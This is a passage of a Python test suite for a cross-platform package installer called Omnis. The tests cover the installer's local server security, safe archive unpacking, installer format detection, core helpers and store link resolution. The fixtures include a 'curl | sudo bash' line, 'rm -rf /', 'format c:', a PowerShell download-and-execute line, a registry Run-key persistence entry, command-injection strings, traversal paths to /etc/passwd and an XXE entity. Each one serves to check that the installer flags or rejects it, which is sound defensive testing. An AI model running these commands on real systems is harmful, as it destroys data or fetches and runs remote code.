#!/usr/bin/env python3
"""Omnis tests: security, safe unpacking, file formats, core, store.

    python3 tests/test_omnis.py              # offline, a few seconds, touches nothing of yours
    OMNIS_NET=1 python3 tests/test_omnis.py  # also the tests that need the internet
    python3 tests/test_omnis.py -k Seguridad # one group

Everything is written to a throw-away folder (in RAM when /dev/shm exists): no file of the
user, no menu entry and no package is ever touched. Nothing downloaded is ever executed.
"""
import atexit
import http.client
import io
import json
import os
import shutil
import stat
import struct
import sys
import tarfile
import tempfile
import threading
import unittest
import zipfile
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
TMP = Path(tempfile.mkdtemp(prefix="omnis-test-", dir="/dev/shm" if os.path.isdir("/dev/shm") else None))
atexit.register(shutil.rmtree, TMP, True)   # also when this file is only imported
for k, sub in (("OMNIS_HOME", "home"), ("OMNIS_CACHE", "cache"), ("OMNIS_MENU", "menu"), ("OMNIS_BIN", "bin"), ("XDG_RUNTIME_DIR", "run")):
    os.environ[k] = str(TMP / sub)
os.environ["OMNIS_IDLE"] = "0"
sys.dont_write_bytecode = True
sys.path.insert(0, str(ROOT / "backend"))

import core       # noqa: E402
import formats    # noqa: E402
import inspector  # noqa: E402
import links      # noqa: E402
import server     # noqa: E402
import store      # noqa: E402
import system     # noqa: E402

NET = os.environ.get("OMNIS_NET") == "1"


class Ctx:
    """Stand-in for a running job."""
    def __init__(self):
        self.lines, self.data, self.result, self.terminal = [], {}, None, False

    def log(self, s):
        self.lines.append(s)

    def check(self):
        pass

    def progress(self, *a):
        pass


def tar_bytes(members):
    """members: list of (TarInfo kwargs, data or None)."""
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as t:
        for kw, data in members:
            ti = tarfile.TarInfo(kw.pop("name"))
            for k, v in kw.items():
                setattr(ti, k, v)
            if data is not None:
                ti.size = len(data)
            t.addfile(ti, io.BytesIO(data) if data is not None else None)
    buf.seek(0)
    return buf


# --------------------------------------------------------------------------- security of the local server
class TestSeguridad(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.srv = server.make_server(0)
        cls.port = cls.srv.server_port
        server.write_run(cls.port)
        threading.Thread(target=cls.srv.serve_forever, daemon=True).start()

    @classmethod
    def tearDownClass(cls):
        cls.srv.shutdown()
        cls.srv.server_close()

    def req(self, method, path, body=None, headers=None, token=True):
        c = http.client.HTTPConnection("127.0.0.1", self.port, timeout=20)
        h = {"Host": f"127.0.0.1:{self.port}"}
        if token:
            h["X-Omnis-Token"] = server.TOKEN
        if body is not None and not isinstance(body, bytes):
            body = json.dumps(body).encode()
            h["Content-Type"] = "application/json"
        h.update(headers or {})
        c.request(method, path, body=body, headers=h)
        r = c.getresponse()
        data = r.read()
        c.close()
        try:
            data = json.loads(data)
        except ValueError:
            pass
        return r.status, data, r

    def test_sin_token_401(self):
        self.assertEqual(self.req("GET", "/api/info", token=False)[0], 401)

    def test_token_falso_401(self):
        self.assertEqual(self.req("GET", "/api/info", token=False, headers={"X-Omnis-Token": "x" * 43})[0], 401)

    def test_host_ajeno_403(self):   # DNS rebinding
        self.assertEqual(self.req("GET", "/api/info", headers={"Host": "evil.example"})[0], 403)
        self.assertEqual(self.req("GET", "/", token=False, headers={"Host": "evil.example"})[0], 403)

    def test_origin_ajeno_403(self):
        self.assertEqual(self.req("POST", "/api/ticket", {}, headers={"Origin": "https://evil.example"})[0], 403)

    def test_cross_site_403(self):
        self.assertEqual(self.req("GET", "/api/info", headers={"Sec-Fetch-Site": "cross-site"})[0], 403)

    def test_no_hay_api_exec(self):
        for p in ("/api/exec", "/api/run", "/api/shell"):
            self.assertEqual(self.req("POST", p, {"cmd": "id"})[0], 404, p)

    def test_ticket_un_solo_uso(self):
        s, d, _ = self.req("POST", "/api/ticket", {})
        self.assertEqual(s, 200)
        ok = self.req("POST", "/api/hello", {}, headers={"X-Omnis-Ticket": d["ticket"]}, token=False)
        self.assertEqual(ok[0], 200)
        self.assertEqual(ok[1]["token"], server.TOKEN)
        self.assertEqual(self.req("POST", "/api/hello", {}, headers={"X-Omnis-Ticket": d["ticket"]}, token=False)[0], 401)
        self.assertEqual(self.req("POST", "/api/hello", {}, headers={"X-Omnis-Ticket": "inventado"}, token=False)[0], 401)

    def test_ticket_pide_token(self):
        self.assertEqual(self.req("POST", "/api/ticket", {}, token=False)[0], 401)

    def test_cabeceras(self):
        s, _d, r = self.req("GET", "/", token=False)
        self.assertEqual(s, 200)
        csp = r.getheader("Content-Security-Policy")
        self.assertIn("script-src 'self'", csp)
        self.assertNotIn("unsafe-eval", csp)
        self.assertEqual(r.getheader("X-Frame-Options"), "DENY")
        self.assertEqual(r.getheader("X-Content-Type-Options"), "nosniff")
        self.assertIsNone(r.getheader("Access-Control-Allow-Origin"))

    def test_no_sale_de_ui(self):
        for p in ("/../backend/core.py", "/%2e%2e/backend/core.py", "/..%2fbackend/core.py", "//etc/passwd", "/../../../../etc/passwd"):
            self.assertIn(self.req("GET", p, token=False)[0], (403, 404), p)

    def test_ficheros_de_arranque_privados(self):
        run = server.RUN
        self.assertEqual(stat.S_IMODE(run.stat().st_mode), 0o700)
        self.assertEqual(stat.S_IMODE((run / "server.json").stat().st_mode), 0o600)

    def test_subida_con_nombre_peligroso(self):
        s, d, _ = self.req("PUT", "/api/upload?name=../../.bashrc", b"hola", headers={"Content-Type": "application/octet-stream"})
        self.assertEqual(s, 200, d)
        files = list((core.CACHE / "uploads").rglob("*"))
        self.assertTrue(all(core.CACHE / "uploads" in f.parents for f in files))
        self.assertFalse((TMP / ".bashrc").exists())

    def test_ficha_inexistente(self):
        self.assertIn(self.req("GET", "/api/subject/0123456789abcdef")[0], (400, 404))
        s, d, _ = self.req("POST", "/api/install", {"subject": "0123456789abcdef", "route": "x"})
        self.assertIn(s, (400, 404))

    def test_quitar_solo_nombres_validos(self):
        s, d, _ = self.req("POST", "/api/remove", {"kind": "native", "pkg": "a;rm -rf ~"})
        self.assertEqual(s, 400)

    def test_cuerpo_gigante(self):
        s, _d, _ = self.req("POST", "/api/refs", b"{" + b" " * 1_100_000 + b"}", headers={"Content-Type": "application/json"})
        self.assertEqual(s, 400)

    def test_ajustes_de_donaciones(self):
        d = self.req("GET", "/api/info")[1]
        self.assertIn("donate", d)
        self.assertFalse(d["donate_hidden"])
        for bad in ({"donate_hidden": "sí"}, {"theme": "x"}, [True]):
            self.assertEqual(self.req("POST", "/api/settings", bad)[0], 400)
        self.assertEqual(self.req("POST", "/api/settings", {"donate_hidden": True}, token=False)[0], 401)
        self.assertEqual(self.req("POST", "/api/settings", {"donate_hidden": True})[0], 200)
        self.assertTrue(self.req("GET", "/api/info")[1]["donate_hidden"])
        old = core.DONATE_URL
        try:
            core.DONATE_URL = "http://example.com/donar"    # only https pages
            self.assertEqual(self.req("GET", "/api/info")[1]["donate"], "")
            core.DONATE_URL = "https://example.com/donar"
            self.assertEqual(self.req("GET", "/api/info")[1]["donate"], "https://example.com/donar")
        finally:
            core.DONATE_URL = old
            core.settings(donate_hidden=False)

    def test_longitud_falsa(self):
        for n in ("-1", "abc"):
            self.assertEqual(self.req("POST", "/api/settings", b"{}", {"Content-Length": n})[0], 400)

    def test_info(self):
        s, d, _ = self.req("GET", "/api/info")
        self.assertEqual(s, 200)
        for k in ("distro", "arch", "manager", "session"):
            self.assertIn(k, d)


# --------------------------------------------------------------------------- unpacking never escapes its folder
class TestExtraccion(unittest.TestCase):
    def setUp(self):
        self.dest = Path(tempfile.mkdtemp(dir=TMP))

    def test_tar_normal(self):
        formats.extract_tar(tar_bytes([({"name": "app/bin/hola", "mode": 0o755}, b"#!/bin/sh\n")]), self.dest)
        f = self.dest / "app/bin/hola"
        self.assertTrue(f.is_file())

    def test_tar_slip(self):
        for bad in ("../fuera", "a/../../fuera", "../../../../tmp/fuera"):
            with self.assertRaises(core.OmnisError, msg=bad):
                formats.extract_tar(tar_bytes([({"name": bad}, b"x")]), self.dest)
        self.assertFalse((self.dest.parent / "fuera").exists())
        formats.extract_tar(tar_bytes([({"name": "/etc/omnis-test"}, b"x")]), self.dest)   # absolute: kept inside, like GNU tar
        self.assertTrue((self.dest / "etc/omnis-test").exists())
        self.assertFalse(Path("/etc/omnis-test").exists())

    def test_tar_enlace_fuera(self):
        with self.assertRaises(core.OmnisError):
            formats.extract_tar(tar_bytes([({"name": "x", "type": tarfile.SYMTYPE, "linkname": "/etc/passwd"}, None)]), self.dest)
        with self.assertRaises(core.OmnisError):
            formats.extract_tar(tar_bytes([({"name": "x", "type": tarfile.SYMTYPE, "linkname": "../../.."}, None)]), self.dest)

    def test_tar_escribir_a_traves_de_enlace(self):
        """A link to an inside folder is fine; a file through a link that leaves is not."""
        evil = tar_bytes([({"name": "d", "type": tarfile.SYMTYPE, "linkname": "."}, None), ({"name": "d/ok"}, b"1")])
        formats.extract_tar(evil, self.dest)
        self.assertTrue((self.dest / "ok").exists())

    def test_tar_enlaces_de_sistema_reenraizados(self):
        formats.extract_tar(tar_bytes([({"name": "usr/lib/a.so"}, b"x"), ({"name": "usr/lib/b.so", "type": tarfile.SYMTYPE, "linkname": "/usr/lib/a.so"}, None)]),
                            self.dest, root_links=True)
        link = self.dest / "usr/lib/b.so"
        self.assertTrue(link.is_symlink())
        self.assertFalse(os.readlink(link).startswith("/"))
        self.assertEqual(link.read_bytes(), b"x")

    def test_tar_sin_setuid(self):
        formats.extract_tar(tar_bytes([({"name": "su", "mode": 0o4755}, b"x")]), self.dest)
        self.assertFalse((self.dest / "su").stat().st_mode & (stat.S_ISUID | stat.S_ISGID))

    def test_zip_slip(self):
        z = self.dest.parent / "evil.zip"
        with zipfile.ZipFile(z, "w") as w:
            w.writestr("../fuera.txt", "x")
        with self.assertRaises(core.OmnisError):
            formats.extract_zip(z, self.dest)

    def test_7zip_encerrado(self):
        """7-Zip reads untrusted discs: in its jail it can write only to its destination, and has no network."""
        import subprocess
        dest = TMP / "jail-dest"
        dest.mkdir(exist_ok=True)
        argv = formats.jail(["sh", "-c", f"echo x > {TMP}/escapado.txt; echo y > {dest}/dentro.txt"], [dest])
        if argv[0] == "sh":
            self.skipTest("bubblewrap is not usable here")
        subprocess.run(argv, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=20)
        self.assertFalse((TMP / "escapado.txt").exists())
        self.assertTrue((dest / "dentro.txt").exists())
        net = subprocess.run(formats.jail(["cat", "/proc/net/dev"]), stdout=subprocess.PIPE, timeout=20).stdout.decode()
        self.assertEqual([ln.split(":")[0].strip() for ln in net.splitlines()[2:]], ["lo"])

    def test_zip_barras_de_windows(self):
        z = self.dest.parent / "win.zip"
        with zipfile.ZipFile(z, "w") as w:
            w.writestr("..\\..\\fuera.txt", "x")
        with self.assertRaises(core.OmnisError):
            formats.extract_zip(z, self.dest)


# --------------------------------------------------------------------------- reading installers without running them
def make_deb(path, control):
    def tgz(name, data):
        b = io.BytesIO()
        with tarfile.open(fileobj=b, mode="w:gz") as t:
            ti = tarfile.TarInfo(name)
            ti.size = len(data)
            t.addfile(ti, io.BytesIO(data))
        return b.getvalue()
    members = [("debian-binary", b"2.0\n"), ("control.tar.gz", tgz("./control", control.encode())), ("data.tar.gz", tgz("./usr/bin/hola", b"#!/bin/sh\n"))]
    with open(path, "wb") as f:
        f.write(b"!<arch>\n")
        for name, data in members:
            f.write(f"{name:<16}{0:<12}{0:<6}{0:<6}{100644:<8}{len(data):<10}`\n".encode())
            f.write(data + (b"\n" if len(data) % 2 else b""))


def make_pe(path, machine=0x8664, gui=True):
    dos = b"MZ" + b"\0" * 58 + struct.pack("<I", 64)
    opt = bytearray(240)
    opt[0:2] = b"\x0b\x02"
    opt[68:70] = struct.pack("<H", 2 if gui else 3)
    coff = struct.pack("<HHIIIHH", machine, 0, 0, 0, 0, len(opt), 0x22)
    Path(path).write_bytes(dos + b"PE\0\0" + coff + bytes(opt))


class TestFormatos(unittest.TestCase):
    def test_deb(self):
        p = TMP / "hola_1.0_amd64.deb"
        make_deb(p, "Package: hola\nVersion: 1.0-2\nArchitecture: amd64\nDescription: Saluda\n Larga.\n")
        c = formats.deb_control(p)
        self.assertEqual((c["Package"], c["Version"], c["Architecture"]), ("hola", "1.0-2", "amd64"))
        self.assertIn("/usr/bin/hola", formats.deb_list(p))
        card = inspector.inspect(str(p))
        self.assertEqual((card["kind"], card["family"], card["name"], card["version"]), ("deb", "linux", "hola", "1.0-2"))
        self.assertEqual(len(card["sha256"]), 64)

    def test_pe(self):
        p = TMP / "setup.exe"
        make_pe(p)
        i = formats.pe_info(p)
        self.assertEqual(i["arch"], "x86_64")
        self.assertTrue(i["gui"])
        self.assertEqual(inspector.inspect(str(p))["family"], "windows")

    def test_elf_needed_sin_ejecutar(self):
        ls = "/bin/ls" if os.path.exists("/bin/ls") else sys.executable
        info = formats.elf_needed(ls)
        if info is None:
            self.skipTest("no ELF here")
        self.assertTrue(any(n.startswith("libc") for n in info["needed"]) or not info["needed"])
        self.assertIsNone(formats.elf_needed(__file__))

    def test_script_peligroso(self):
        p = TMP / "instala.sh"
        p.write_text("#!/bin/sh\ncurl -fsSL https://example.com/x | sudo bash\nrm -rf /\n")
        card = inspector.inspect(str(p))
        self.assertEqual(card["kind"], "script")
        self.assertTrue(card["warnings"])

    def test_detect_por_contenido(self):
        p = TMP / "foto.deb"          # the name lies: the bytes decide
        p.write_bytes(b"\x89PNG\r\n\x1a\n" + b"\0" * 64)
        self.assertNotEqual(inspector.detect(str(p)), "deb")


# --------------------------------------------------------------------------- every format of every system
def make_zip(path, files, stored=False):
    with zipfile.ZipFile(path, "w", zipfile.ZIP_STORED if stored else zipfile.ZIP_DEFLATED) as z:
        for n, d in files.items():
            z.writestr(n, d)
    return path


MANIFEST = """<?xml version="1.0"?><!DOCTYPE p [<!ENTITY e SYSTEM "file:///etc/passwd">]>
<Package><Identity Name="Acme.Notas" Version="1.2.3.0" ProcessorArchitecture="x64" Publisher="CN=Acme"/>
<Properties><DisplayName>Notas</DisplayName><PublisherDisplayName>Acme &e;</PublisherDisplayName></Properties>
<Applications><Application Id="App" Executable="Notas\\notas.exe" EntryPoint="Windows.FullTrustApplication"/></Applications></Package>"""


def fake_iso(path, label):
    """Just enough of an ISO 9660 disc: the volume descriptor with its name."""
    data = bytearray(0x9000)
    data[0x8000:0x8006] = b"\x01CD001"
    data[0x8028:0x8048] = label.ljust(32).encode()
    Path(path).write_bytes(bytes(data))
    return path


class TestTodosLosFormatos(unittest.TestCase):
    def pe_bytes(self):
        make_pe(TMP / "pe.exe")
        return (TMP / "pe.exe").read_bytes()

    def routes(self, card):
        return [r.id for r in links.file_routes(card)]

    def test_msix(self):
        p = make_zip(TMP / "notas.msix", {"AppxManifest.xml": MANIFEST, "Notas/notas.exe": self.pe_bytes()})
        card = inspector.inspect(str(p))
        self.assertEqual((card["kind"], card["family"], card["name"], card["version"]), ("msix", "windows", "Notas", "1.2.3.0"))
        self.assertEqual(card["extra"]["exe"], "Notas\\notas.exe")
        self.assertTrue(self.routes(card))

    def test_msix_sin_entidades(self):
        m = formats.appx_manifest(MANIFEST)
        self.assertEqual(m["publisher"], "Acme &e;")     # never expanded: no file of the PC gets in
        self.assertNotIn("root:", json.dumps(m))

    def test_msix_bundle(self):
        inner = io.BytesIO()
        make_zip(inner, {"AppxManifest.xml": MANIFEST, "Notas/notas.exe": self.pe_bytes()})
        lang = io.BytesIO()
        make_zip(lang, {"AppxManifest.xml": "<Package/>"})
        p = make_zip(TMP / "notas.msixbundle", {"AppxMetadata/AppxBundleManifest.xml": "<Bundle/>", "Notas_1.2.3.0_language-es.msix": lang.getvalue(),
                                                "Notas_1.2.3.0_x64.msix": inner.getvalue(), "Notas_1.2.3.0_scale-200.msix": lang.getvalue()}, stored=True)
        self.assertEqual(inspector.detect(str(p)), "msix")
        self.assertEqual(formats.msix_info(p)["inner"], "Notas_1.2.3.0_x64.msix")
        self.assertEqual(formats.msix_pick(["A_language-es.msix", "A_x86.msix", "A_x64.msix", "A_scale-125.msix"]), "A_x64.msix")
        self.assertIsNone(formats.msix_pick(["A_language-es.msix", "A_scale-100.appx"]))

    def test_appinstaller(self):
        p = TMP / "notas.appinstaller"
        p.write_text('<?xml version="1.0"?><AppInstaller Uri="https://example.com/n.appinstaller"><MainPackage Name="Acme.Notas" '
                     'Version="1.0.0.0" Uri="https://example.com/n.msix"/></AppInstaller>')
        card = inspector.inspect(str(p))
        self.assertEqual((card["kind"], card["name"], card["extra"]["appinstaller"]), ("msix", "Notas", "https://example.com/n.msix"))
        p.write_text(p.read_text().replace("https://example.com/n.msix", "http://example.com/n.msix"))
        self.assertIsNone(inspector.inspect(str(p))["extra"]["appinstaller"])   # only https

    def test_scripts_de_windows(self):
        for name, data in (("borra.bat", b"@echo off\r\nformat c: /q\r\n"),
                           ("baja.ps1", b"\xff\xfe" + "iex (New-Object Net.WebClient).DownloadString('http://x')".encode("utf-16-le"))):
            p = TMP / name
            p.write_bytes(data)
            card = inspector.inspect(str(p))
            self.assertEqual((card["kind"], card["family"], card["trust"]["level"]), ("winscript", "windows", "danger"), name)
            self.assertTrue(self.routes(card))

    def test_parches(self):
        p = TMP / "ajustes.reg"
        p.write_text("Windows Registry Editor Version 5.00\r\n\r\n[HKEY_CURRENT_USER\\Software\\Acme]\r\n")
        card = inspector.inspect(str(p))
        self.assertEqual((card["kind"], card["extra"]["patch"]), ("winpatch", "reg"))
        self.assertTrue(self.routes(card))
        ole = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\0" * 600
        for name, data, kind, patch in (("arreglo.msp", ole, "winpatch", "msp"), ("kb1.msu", b"MSCF" + b"\0" * 600, "winpatch", "msu"),
                                        ("datos.cab", b"MSCF" + b"\0" * 600, "winzip", None), ("setup.msi", ole, "msi", None)):
            (TMP / name).write_bytes(data)
            card = inspector.inspect(str(TMP / name))
            self.assertEqual((card["kind"], card["extra"].get("patch")), (kind, patch), name)
            self.assertTrue(self.routes(card), name)
        self.assertEqual(self.routes(inspector.inspect(str(TMP / "kb1.msu"))), ["vm"])

    def test_dos(self):
        p = TMP / "JUEGO.EXE"
        p.write_bytes(b"MZ" + b"\x90" * 200)
        card = inspector.inspect(str(p))
        self.assertEqual((card["kind"], card["family"]), ("dos", "windows"))
        self.assertEqual(self.routes(card), ["dosbox"])

    def test_aab_y_apk_divididos(self):
        import android
        p = make_zip(TMP / "app.aab", {"BundleConfig.pb": b"\0", "base/manifest/AndroidManifest.xml": b"\0"})
        card = inspector.inspect(str(p))
        self.assertEqual((card["kind"], card["family"], self.routes(card)), ("aab", "android", ["aab"]))
        x = make_zip(TMP / "app.xapk", {"manifest.json": "{}", "config.es.apk": b"1", "config.arm64_v8a.apk": b"2",
                                        "config.x86_64.apk": b"3", "base.apk": b"4"})
        got = [f.name for f in android.split_apks(x, TMP / "split")]
        self.assertTrue(got[0].endswith("base.apk"), got)
        self.assertEqual(len(got), 3 if android.ABI else 4, got)   # only this processor's split
        self.assertEqual(android.split_apks(make_zip(TMP / "uno.apk", {"AndroidManifest.xml": b"\0"}), TMP / "split"), [])

    def test_discos_y_sistemas(self):
        card = inspector.inspect(str(fake_iso(TMP / "w.iso", "Win11_24H2_Spanish_x64")))
        self.assertEqual((card["kind"], card["family"], card["extra"]["os"]), ("osimage", "system", "windows"))
        self.assertTrue(self.routes(card))
        card = inspector.inspect(str(fake_iso(TMP / "m.iso", "Linux Mint 22.3 Cinnamon 64-bit")))
        self.assertEqual((card["kind"], card["extra"]["os"]), ("osimage", "other"))
        self.assertIn("qemu", self.routes(card))
        self.assertEqual(inspector.inspect(str(fake_iso(TMP / "o.iso", "OFFICE16")))["kind"], "iso")   # a disc with a program
        (TMP / "disco.qcow2").write_bytes(b"QFI\xfb" + b"\0" * 600)
        card = inspector.inspect(str(TMP / "disco.qcow2"))
        self.assertEqual((card["kind"], card["extra"]["disk"]), ("osimage", True))

    def test_comprimidos_por_contenido(self):
        (TMP / "paquete.bin").write_bytes(inspector.SEVEN + b"\0" * 600)
        self.assertNotEqual(inspector.detect(str(TMP / "paquete.bin")), "unknown")
        t = io.BytesIO()
        with tarfile.open(fileobj=t, mode="w") as tf:
            info = tarfile.TarInfo("app/bin/app")
            info.size = 1
            tf.addfile(info, io.BytesIO(b"x"))
        (TMP / "app.dat").write_bytes(t.getvalue())
        self.assertNotEqual(inspector.detect(str(TMP / "app.dat")), "unknown")

    def test_nunca_una_maquina_virtual_sin_pedirla(self):
        for name, data in (("kb2.msu", b"MSCF" + b"\0" * 600), ("sin.reg", b"REGEDIT4\r\n")):
            (TMP / name).write_bytes(data)
            card = inspector.inspect(str(TMP / name))
            self.assertFalse([r.id for r in links.file_routes(card) if links.automatic(r)], name)
            with self.assertRaises(core.OmnisError):
                links.best_route_steps(card)

    def test_lo_peligroso_pide_confirmacion(self):
        p = TMP / "malo.bat"
        p.write_bytes(b"@echo off\r\nreg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x /d y\r\n")
        card = inspector.inspect(str(p))
        self.assertEqual(card["trust"]["level"], "danger")
        with self.assertRaises(core.OmnisError):   # downloaded from a link: never run by itself
            core.inspect_steps(Ctx(), p, lambda c: self.fail("it ran"))
        sid = server.file_subject(p)[0]
        rid = server.view_subject(sid)["routes"][0]["id"]

        class H:
            def __init__(self, d):
                self.d = d

            def body(self):
                return self.d
        with self.assertRaises(core.OmnisError):
            server.api_install(H({"subject": sid, "route": rid}), {})

    def test_desconocido_lo_dice(self):
        (TMP / "rareza.qzx").write_bytes(b"\x01\x02\x03 nada conocido " * 20)
        card = inspector.inspect(str(TMP / "rareza.qzx"))
        self.assertEqual(card["kind"], "unknown")
        self.assertTrue(card["warnings"])

    def test_cada_tipo_tiene_via(self):
        dummy = TMP / "x.bin"
        dummy.write_bytes(b"x" * 100)
        for k in inspector.KINDS:
            if k == "unknown":
                continue
            card = {"path": str(dummy), "file": "x.bin", "kind": k, "family": inspector.FAMILY[k], "name": "Prueba", "version": "", "arch": "",
                    "description": "", "publisher": "", "size": "1", "bytes": 100, "sha256": "", "warnings": [], "icon": None, "extra": {},
                    "trust": {"level": "unknown"}}
            self.assertTrue(links.file_routes(card), k)


# --------------------------------------------------------------------------- core
class TestNucleo(unittest.TestCase):
    def test_slug(self):
        self.assertEqual(core.slug("../.."), "app")
        self.assertNotIn("/", core.slug("a/b\\c"))
        self.assertEqual(core.slug(""), "app")

    def test_exec_quote(self):
        self.assertEqual(core.exec_quote("/usr/bin/vlc"), "/usr/bin/vlc")
        self.assertEqual(core.exec_quote("/a b/c"), '"/a b/c"')
        self.assertIn(core.exec_quote("100%"), ("100%%", '"100%%"'))
        self.assertEqual(core.exec_quote('$(x)"'), '"\\\\$(x)\\\\""')

    def test_as_root_cita(self):
        argv = core.as_root([["apt-get", "install", "-y", "a; rm -rf ~"]])
        script = argv[-1]
        self.assertIn("'a; rm -rf ~'", script)
        self.assertEqual(argv[-3:-1], ["/bin/sh", "-c"])

    def test_registro_y_borrado_seguro(self):
        ctx = Ctx()
        mine = core.APPS / "prueba"
        mine.mkdir(parents=True)
        outside = TMP / "no-es-de-omnis.txt"
        outside.write_text("guardado")
        core.Registry.put("prueba", name="Prueba", kind="portable", paths=[str(mine), str(outside)])
        self.assertIn("prueba", core.Registry.all())
        core.remove_paths(ctx, core.Registry.all()["prueba"]["paths"])
        core.Registry.drop("prueba")
        self.assertFalse(mine.exists())
        self.assertTrue(outside.exists(), "Omnis must never delete what it did not create")
        self.assertNotIn("prueba", core.Registry.all())

    def test_ours(self):
        self.assertFalse(core.ours(Path.home() / ".bashrc"))
        self.assertFalse(core.ours("/usr/bin/python3"))
        self.assertFalse(core.ours(core.MENU / "firefox.desktop"))
        self.assertTrue(core.ours(core.MENU / "omnis-x.desktop"))

    def test_acceso_del_menu(self):
        f = core.desktop_entry("t1", "Prueba\nExec=malo", ["/opt/a b/run", "--x=$HOME"], None, "c")
        text = Path(f).read_text()
        self.assertEqual(text.count("\nExec="), 1)
        self.assertIn('Exec="/opt/a b/run" "--x=\\\\$HOME"', text)

    def test_trabajo_que_falla(self):
        def boom(ctx):
            raise core.OmnisError("falló", "failed")
        j = core.Job(core.T("x", "x"), [core.Step(core.T("a", "a"), fn=boom)])
        self.assertFalse(j.execute())
        self.assertEqual(j.state, "failed")
        self.assertEqual(j.error, {"es": "falló", "en": "failed"})

    def test_trabajo_con_bug(self):
        j = core.Job(core.T("x", "x"), [core.Step(core.T("a", "a"), fn=lambda ctx: 1 / 0)])
        self.assertFalse(j.execute())
        self.assertIn("ZeroDivisionError", j.error["en"])

    def test_descarga_solo_https(self):
        with self.assertRaises(core.OmnisError):
            core.fetch("http://example.com/")
        with self.assertRaises(core.OmnisError):
            core.fetch("file:///etc/passwd")

    def test_abrir_con_uri(self):
        import importlib.machinery
        import importlib.util
        loader = importlib.machinery.SourceFileLoader("omnis_cli", str(ROOT / "bin/omnis"))
        cli = importlib.util.module_from_spec(importlib.util.spec_from_loader("omnis_cli", loader))
        loader.exec_module(cli)
        f = TMP / "Mi instalador ñ.deb"
        f.write_bytes(b"x")
        self.assertEqual(cli.local_path("file://" + str(f).replace(" ", "%20").replace("ñ", "%C3%B1")), f)
        self.assertEqual(cli.local_path(str(f)), f)

    def test_sistema(self):
        i = system.info()
        self.assertIn(i["arch"], ("x86_64", "aarch64", "armv7l", "i686", "riscv64"))
        self.assertTrue(system.VALID.match("libreoffice-writer"))
        self.assertFalse(system.VALID.match("a;b"))
        self.assertFalse(system.VALID.match("-rf"))


# --------------------------------------------------------------------------- store and links
YAML = """PackageIdentifier: Notepad++.Notepad++
PackageVersion: 8.7
InstallerType: nullsoft
Installers:
- Architecture: x86
  InstallerUrl: https://example.com/npp.x86.exe
  InstallerSha256: AAAA
- Architecture: x64
  InstallerUrl: https://example.com/npp.x64.exe
  InstallerSha256: BBBB
- Architecture: arm64
  InstallerUrl: http://example.com/npp.arm64.exe
  InstallerSha256: CCCC
ManifestType: installer
"""


class TestTienda(unittest.TestCase):
    def test_yaml_winget(self):
        items = store.yaml_installers(YAML)
        self.assertEqual(len(items), 3)
        self.assertEqual(items[1]["InstallerType"], "nullsoft")
        if system.ARCH == "x86_64":
            self.assertEqual(store.winget_pick(items)["InstallerSha256"], "BBBB")

    def test_puntuacion_de_archivos(self):
        s = links.score_asset
        self.assertIsNone(s("app.AppImage.sha256"))
        self.assertIsNone(s("checksums.txt"))
        self.assertIsNone(s("nvim-wasm-emscripten.zip"))
        self.assertEqual(s("Setup-1.0.exe")[1], "windows")
        self.assertEqual(s("app-1.0.apk")[1], "android")
        self.assertEqual(s("app.dmg")[1], "apple")
        if system.ARCH == "x86_64":
            self.assertGreater(s("App-x86_64.AppImage")[0], s("app-linux-x86_64.tar.gz")[0])
            self.assertIsNone(s("app-linux-arm64.tar.gz"))

    def test_enlaces_sin_red(self):
        name, routes = links.resolve("ppa:obsproject/obs-studio")
        self.assertEqual(routes[0].id, "ppa")
        name, routes = links.resolve("https://play.google.com/store/apps/details?id=org.telegram.messenger")
        self.assertEqual(name, "org.telegram.messenger")
        self.assertIsNone(links.resolve("vlc"))
        with self.assertRaises(core.OmnisError):
            links.resolve("http://example.com/app.deb")

    def test_ppa_con_inyeccion(self):
        r = links.resolve("ppa:a/b;rm -rf ~")
        self.assertTrue(r is None or all("rm -rf" not in json.dumps(x.view()) for x in r[1]))

    @unittest.skipUnless(NET, "OMNIS_NET=1")
    def test_busqueda_real(self):
        r = store.search("vlc")
        self.assertEqual(r["results"][0]["name"], "VLC")

    @unittest.skipUnless(NET, "OMNIS_NET=1")
    def test_github_real(self):
        name, routes = links.resolve("BurntSushi/ripgrep")
        self.assertTrue(any(x.id.startswith("asset") for x in routes))

# --------------------------------------------------------------------------- every distro, simulated
# What each distro says (os-release), which tools it has, and what those tools answer. Omnis must pick the
# right manager, understand the answers and build the right commands. Nothing real is run.
DISTROS = {
    "Linux Mint": ({"ID": "linuxmint", "ID_LIKE": "ubuntu debian"}, {"apt-get", "dpkg", "apt-cache"}, "apt"),
    "Debian": ({"ID": "debian"}, {"apt-get", "dpkg"}, "apt"),
    "Pop!_OS": ({"ID": "pop", "ID_LIKE": "ubuntu debian"}, {"apt-get", "dpkg"}, "apt"),
    "Fedora": ({"ID": "fedora"}, {"dnf", "rpm"}, "dnf"),
    "Rocky": ({"ID": "rocky", "ID_LIKE": "rhel centos fedora"}, {"dnf", "rpm"}, "dnf"),
    "openSUSE": ({"ID": "opensuse-tumbleweed", "ID_LIKE": "opensuse suse"}, {"zypper", "rpm"}, "zypper"),
    "Arch": ({"ID": "arch"}, {"pacman"}, "pacman"),
    "Manjaro": ({"ID": "manjaro", "ID_LIKE": "arch"}, {"pacman"}, "pacman"),
    "Fedora+apt": ({"ID": "fedora"}, {"dnf", "rpm", "apt-get"}, "dnf"),
    "Alpine": ({"ID": "alpine"}, {"apk"}, "apk"),
    "Void": ({"ID": "void"}, {"xbps-install", "xbps-query"}, "xbps"),
    "Solus": ({"ID": "solus"}, {"eopkg"}, "eopkg"),
    "Gentoo": ({"ID": "gentoo"}, {"emerge"}, "emerge"),
    "NixOS": ({"ID": "nixos"}, {"nix"}, "nix"),
}
ANSWERS = {
    "pacman -Ss": "extra/vlc 3.0.21-10\n    Free and open source multimedia player\nextra/vlc-plugin-ffmpeg 3.0.21-10 (vlc-plugins-all)\n    FFmpeg plugin\n",
    "pacman -Qqo": "coreutils\n", "pacman -Q": "bash 5.2.037-1\n",
    "apk search": "vlc-3.0.21-r7 - A multi-platform MPEG, VCD/DVD, and DivX player\nvlc-dev-3.0.21-r7 - (development files)\n",
    "apk info": "/bin/busybox is owned by busybox-1.37.0-r12\n", "apk list": "bash-5.2.37-r0 x86_64 {bash} (GPL-3.0-or-later) [installed]\n",
